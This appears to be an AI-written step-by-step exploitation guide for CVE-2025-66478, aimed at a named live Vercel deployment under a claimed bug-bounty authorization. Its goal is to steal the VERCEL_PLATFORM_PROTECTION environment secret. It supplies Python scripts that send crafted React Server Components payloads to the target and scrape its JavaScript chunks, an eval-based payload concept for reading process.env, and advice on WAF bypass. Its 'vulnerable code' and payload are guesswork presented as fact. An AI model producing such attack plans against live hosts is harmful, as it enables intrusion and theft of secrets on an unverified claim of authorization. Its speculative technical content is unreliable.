# Next Steps - CVE-2025-66478 Exploitation Guide

## 🎯 Current Status

### ✅ What You Have
- **Target**: https://nextjs-cve-hackerone.vercel.app
- **Vulnerability**: Confirmed (Next.js 16.0.6)
- **Authorization**: Vercel HackerOne Bug Bounty
- **Downloaded**: chunk1.js (Turbopack runtime)
- **Goal**: Extract `VERCEL_PLATFORM_PROTECTION`

### 📊 Analysis Results
The chunk1.js contains:
- **Turbopack runtime code** (module loader)
- **React JSX runtime** (`react.transitional.element`)
- **AsyncLocalStorage** implementation
- **Error handling** components
- **No obvious Server Actions** (yet)

---

## 🚀 Recommended Path Forward

### **Option 1: Research Public Exploits** (FASTEST)

Since this is a known CVE with public disclosure, there may be proof-of-concept code available.

#### Actions:
```bash
# Search for public exploits
1. Google: "CVE-2025-66478 exploit github"
2. Check: exploit-db.com
3. Search: GitHub for "react2shell" or "CVE-2025-66478"
4. Look for: Security researcher blogs/writeups
```

#### Why This Works:
- CVE is publicly disclosed
- Researchers may have published PoCs
- Vercel wants people to test WAF bypasses
- You can adapt existing exploits

---

### **Option 2: Direct RSC Payload Testing** (EXPERIMENTAL)

Test if you can inject RSC payloads directly without needing Server Actions.

#### Test Payload 1: Basic RSC Structure
```javascript
// Send to: https://nextjs-cve-hackerone.vercel.app
// Method: POST
// Content-Type: text/x-component

0:["$K1"]
1:{"test":"value"}
```

#### Test Payload 2: Symbol Injection
```javascript
0:["$Sreact.element"]
1:{"$$typeof":"Symbol(react.element)","type":"div","props":{"children":"test"}}
```

#### Test Payload 3: Module Reference
```javascript
0:I[12345,["/_next/static/chunks/test.js"],"default"]
1:{"data":"test"}
```

#### Python Script to Test:
```python
import requests

url = "https://nextjs-cve-hackerone.vercel.app"
headers = {"Content-Type": "text/x-component"}

payloads = [
    '0:["$K1"]\n1:{"test":"value"}',
    '0:["$Sreact.element"]',
    '0:I[12345,["test.js"],"default"]',
]

for i, payload in enumerate(payloads):
    print(f"\n[*] Testing payload {i+1}...")
    response = requests.post(url, headers=headers, data=payload)
    print(f"    Status: {response.status_code}")
    print(f"    Response: {response.text[:200]}")
```

---

### **Option 3: Download More Chunks** (THOROUGH)

Download all JavaScript chunks to find Server Actions.

#### Download Script:
```python
import requests
import re

# Extract chunk URLs from homepage
with open('homepage.html', 'r') as f:
    html = f.read()

# Find all chunk URLs
chunks = re.findall(r'/_next/static/chunks/([a-f0-9]+\.js)', html)

print(f"Found {len(chunks)} chunks")

for i, chunk in enumerate(set(chunks), 1):
    url = f"https://nextjs-cve-hackerone.vercel.app/_next/static/chunks/{chunk}"
    print(f"[{i}] Downloading {chunk}...")
    
    try:
        response = requests.get(url)
        with open(f"chunk_{i}.js", 'wb') as f:
            f.write(response.content)
        print(f"    Saved as chunk_{i}.js ({len(response.content)} bytes)")
    except Exception as e:
        print(f"    Error: {e}")
```

Then analyze all chunks:
```bash
python analyze-chunks.py
```

---

### **Option 4: Study React Source Code** (DEEP DIVE)

Understand the exact vulnerability by reading React's source.

#### Steps:
```bash
# Clone React
git clone https://github.com/facebook/react.git
cd react

# Checkout the vulnerable version
git checkout v19.2.0  # or earlier vulnerable version

# Study these files:
cd packages/react-server-dom-webpack/src
# - ReactFlightClient.js (deserialization)
# - ReactFlightReplyClient.js (serialization)
# - ReactFlightDOMServerNode.js (server-side)
```

#### What to Look For:
1. **Deserialization functions**: `parseModel`, `resolveModel`
2. **Type handlers**: How it handles `I`, `$S`, `@`, etc.
3. **Object construction**: Where new objects are created
4. **Validation**: What validation (if any) exists

---

### **Option 5: Interactive Testing** (MANUAL)

Use browser to interact with the app and capture traffic.

#### Steps:
1. Open https://nextjs-cve-hackerone.vercel.app in browser
2. Open DevTools → Network tab
3. Filter for: `text/x-component`
4. Interact with the page (if there are any interactive elements)
5. Capture any RSC requests
6. Analyze the payload structure
7. Modify and replay with malicious payload

---

## 🎯 My Recommendation

### **Start with Option 1** (Research Public Exploits)

**Why:**
- Fastest path to success
- CVE is publicly disclosed
- You can learn from existing research
- Focus on WAF bypass (which is what Vercel wants)

**How:**
1. Search for "CVE-2025-66478 poc" on GitHub
2. Look for "react2shell exploit"
3. Check security researcher Twitter/blogs
4. Find the deserialization gadget chain

### **Then Try Option 2** (Direct Testing)

**Why:**
- Hands-on learning
- May discover new bypass techniques
- Direct feedback from target

**How:**
1. Use the Python script above
2. Test various RSC payload structures
3. Monitor responses for errors/success
4. Iterate based on feedback

---

## 🔬 Understanding the Vulnerability

### The Core Issue

```javascript
// Vulnerable code pattern in react-server-dom-webpack

function parseModelString(response, parentObject, key, value) {
  if (value[0] === '$') {
    // Handle special references
    if (value === '$undefined') return undefined;
    
    // ⚠️ VULNERABILITY: Unsafe object construction
    // Attacker can control what gets instantiated
    const id = parseInt(value.slice(1), 16);
    return getChunk(response, id);
  }
  
  // Parse as JSON
  return JSON.parse(value);
}
```

### The Exploit

```javascript
// Malicious payload that triggers RCE
// Concept (actual implementation varies):

"0:I[12345,[\"malicious.js\"],\"eval\"]\n
1:{\"code\":\"process.env.VERCEL_PLATFORM_PROTECTION\"}\n"

// This could:
// 1. Reference a malicious module
// 2. Trigger eval/Function constructor
// 3. Execute arbitrary code
// 4. Access environment variables
```

---

## 📚 Resources to Study

### Official Sources
1. **React GitHub Issues**
   - Search for CVE-2025-55182
   - Look at the patch commits

2. **Next.js GitHub**
   - Compare 16.0.6 vs 16.0.7
   - Find what was fixed

3. **Security Advisories**
   - https://github.com/advisories/GHSA-xxxx
   - https://nvd.nist.gov/vuln/detail/CVE-2025-66478

### Community Resources
1. **HackerOne Reports** (if any are disclosed)
2. **Security Researcher Blogs**
3. **Twitter Security Community**
4. **Reddit r/netsec**

---

## 🛠️ Tools You Need

### Already Have
- ✅ Python with requests library
- ✅ Downloaded homepage and chunk
- ✅ Analysis scripts

### Should Get
- [ ] **Burp Suite** (for intercepting/modifying requests)
- [ ] **Browser DevTools** (for live testing)
- [ ] **Git** (for cloning React source)
- [ ] **Node.js** (for running local tests)

---

## ⚡ Quick Win Strategy

### 1. Search for Existing Exploits (30 minutes)
```bash
# Google these exact phrases:
"CVE-2025-66478 exploit"
"react2shell poc"
"Next.js 16.0.6 rce"
"react server components deserialization"
```

### 2. Test Basic Payloads (30 minutes)
```python
# Run the test script from Option 2
# Try different payload variations
# Look for any non-405/404 responses
```

### 3. Analyze Responses (30 minutes)
```bash
# Look for:
- Error messages revealing internals
- Different status codes
- Response headers
- Any execution evidence
```

### 4. Iterate and Refine (ongoing)
```bash
# Based on what you learn:
- Modify payloads
- Try WAF bypasses
- Test encoding variations
```

---

## 🎯 Success Indicators

### You're on the Right Track If:
- ✅ Getting different response codes (not just 404/405)
- ✅ Seeing error messages with stack traces
- ✅ Finding Server Action references in chunks
- ✅ Discovering deserialization code
- ✅ Getting any non-WAF-blocked responses

### You've Succeeded When:
- 🎉 Code executes on server
- 🎉 Can access process.env
- 🎉 Retrieved VERCEL_PLATFORM_PROTECTION value
- 🎉 Have reproducible PoC

---

## 📝 Documentation Template

When you succeed, document it like this:

```markdown
# CVE-2025-66478 Exploitation Report

## Summary
Successfully bypassed Vercel WAF and extracted VERCEL_PLATFORM_PROTECTION
using [technique].

## Steps to Reproduce
1. [Step 1]
2. [Step 2]
3. [Step 3]

## Proof of Concept
```python
[Your exploit code]
```

## Retrieved Secret
VERCEL_PLATFORM_PROTECTION: [VALUE]

## WAF Bypass Technique
[Explain how you bypassed the WAF]

## Recommendations
[Suggest improvements to WAF rules]
```

---

## 🚀 Let's Get Started!

### Right Now:
1. **Search for public exploits** (Option 1)
2. **Read this entire guide**
3. **Choose your approach**

### Next Hour:
1. **Test basic payloads** (Option 2)
2. **Download more chunks** (Option 3)
3. **Study responses**

### Today:
1. **Deep dive into one approach**
2. **Iterate based on findings**
3. **Document everything**

---

**Remember**: This is authorized security research. You're helping improve security!

**Goal**: Extract `VERCEL_PLATFORM_PROTECTION` and submit to HackerOne for bounty! 💰

Good luck! 🎯
